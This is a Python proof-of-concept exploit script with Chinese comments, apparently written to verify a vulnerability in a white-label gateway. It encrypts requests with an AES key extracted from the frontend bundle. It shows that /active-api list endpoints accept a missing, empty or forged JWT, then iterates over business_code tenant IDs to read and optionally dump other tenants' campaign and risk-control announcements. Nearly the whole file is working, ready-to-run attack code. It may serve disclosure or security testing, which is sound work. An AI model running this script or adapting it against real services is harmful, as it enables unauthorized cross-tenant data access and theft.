#!/usr/bin/env python3
# 白标网关 /active-api 未授权跨租户读取运营活动与风控公告
# 用法: python3 poc.py https://<target> <AES_KEY> [business_code_start] [--dump]
import sys, json, base64, os
import requests, urllib3
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
urllib3.disable_warnings()

BASE = sys.argv[1].rstrip('/')
KEY = sys.argv[2].encode()                     # 32 字节，从前端 bundle 字符串表提取，换站必须重提
START = int(sys.argv[3]) if len(sys.argv) > 3 and sys.argv[3].isdigit() else 30001000
DUMP = '--dump' in sys.argv

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip('=')
def b64ud(s):
    s = s.replace('-', '+').replace('_', '/'); s += '=' * (-len(s) % 4)
    return base64.b64decode(s)
def enc(o):
    iv = os.urandom(12)
    return b64u(iv + AESGCM(KEY).encrypt(iv, json.dumps(o, separators=(',', ':')).encode(), None))
def dec(s):
    r = b64ud(s); return json.loads(AESGCM(KEY).decrypt(r[:12], r[12:], None))

def hdr(bc, jwt=None):
    h = {"Content-Type": "application/json", "origin": BASE, "referer": BASE + "/",
         "version": "1.0.0", "source": "h5", "business": "<BUSINESS_FROM_BUNDLE>",
         "timezone": "Asia/Shanghai", "business_code": str(bc),
         "language": "zh-CN", "content_language": "zh-CN",
         "device_id": "0f9c2b7a1c0d4e5f8a9b0c1d2e3f4a5b"}
    if jwt is not None:
        h["authorization_jwt"] = jwt        # 该路由实测 Nestle 判定：不传/空/伪造值都 200
    return h

def call(path, obj=None, bc=30001002, jwt=None):
    r = requests.post(BASE + path, data=json.dumps({"aes_data": enc(obj or {})}),
                      headers=hdr(bc, jwt), timeout=20, verify=False)
    try:
        j = r.json()
    except Exception:
        return {"status": r.status_code, "raw": r.text[:200]}
    out = {"status": r.status_code, "code": j.get("code"), "msg": j.get("message")}
    d = j.get("data")
    if isinstance(d, dict) and "aes_data" in d:
        try: out["dec"] = dec(d["aes_data"])
        except Exception as e: out["dec_err"] = str(e)
    return out

ACTIVE = "/active-api/v1/active/list"
POPUP  = "/active-api/v1/popUpWindow/popUpWindowList"

if __name__ == '__main__':
    # 0) 三态鉴权对照：证明"未挂登录中间件"而不是"伪造 jwt 才通"
    for name, jwt in (("NO-HEADER", None), ("EMPTY", ""), ("FAKE", "a.b.c")):
        r = call(ACTIVE, {}, bc=30001002, jwt=jwt)
        n = len((r.get("dec") or {}).get("list") or [])
        print(f"[3-state] {name:<10} status={r['status']} code={r['code']} activities={n}")

    # 1) 跨租户遍历
    total_act, total_pop, hits = 0, 0, []
    for bc in range(START, START + 41):
        a = call(ACTIVE, {}, bc=bc)
        n = len((a.get("dec") or {}).get("list") or [])
        p = call(POPUP, {}, bc=bc)
        m = len((p.get("dec") or {}).get("list") or [])
        if n or m:
            hits.append(bc); total_act += n; total_pop += m
            print(f"tenant {bc}: activities={n} popups={m}")
            if DUMP:
                os.makedirs(f"out_{bc}", exist_ok=True)
                json.dump(a, open(f"out_{bc}/activities.json", "w"), ensure_ascii=False, indent=1)
                json.dump(p, open(f"out_{bc}/popup.json", "w"), ensure_ascii=False, indent=1)
    print(f"[summary] tenants_with_data={len(hits)} {hits} activities={total_act} popups={total_pop}")
    # 判据：tenants_with_data>=1 且三态均 200 → 未授权 + 跨租户成立
    # 边界：写/上传/导出变体一律 404；/admin-api /agent-api /finance-api /vip-api 仍 401/402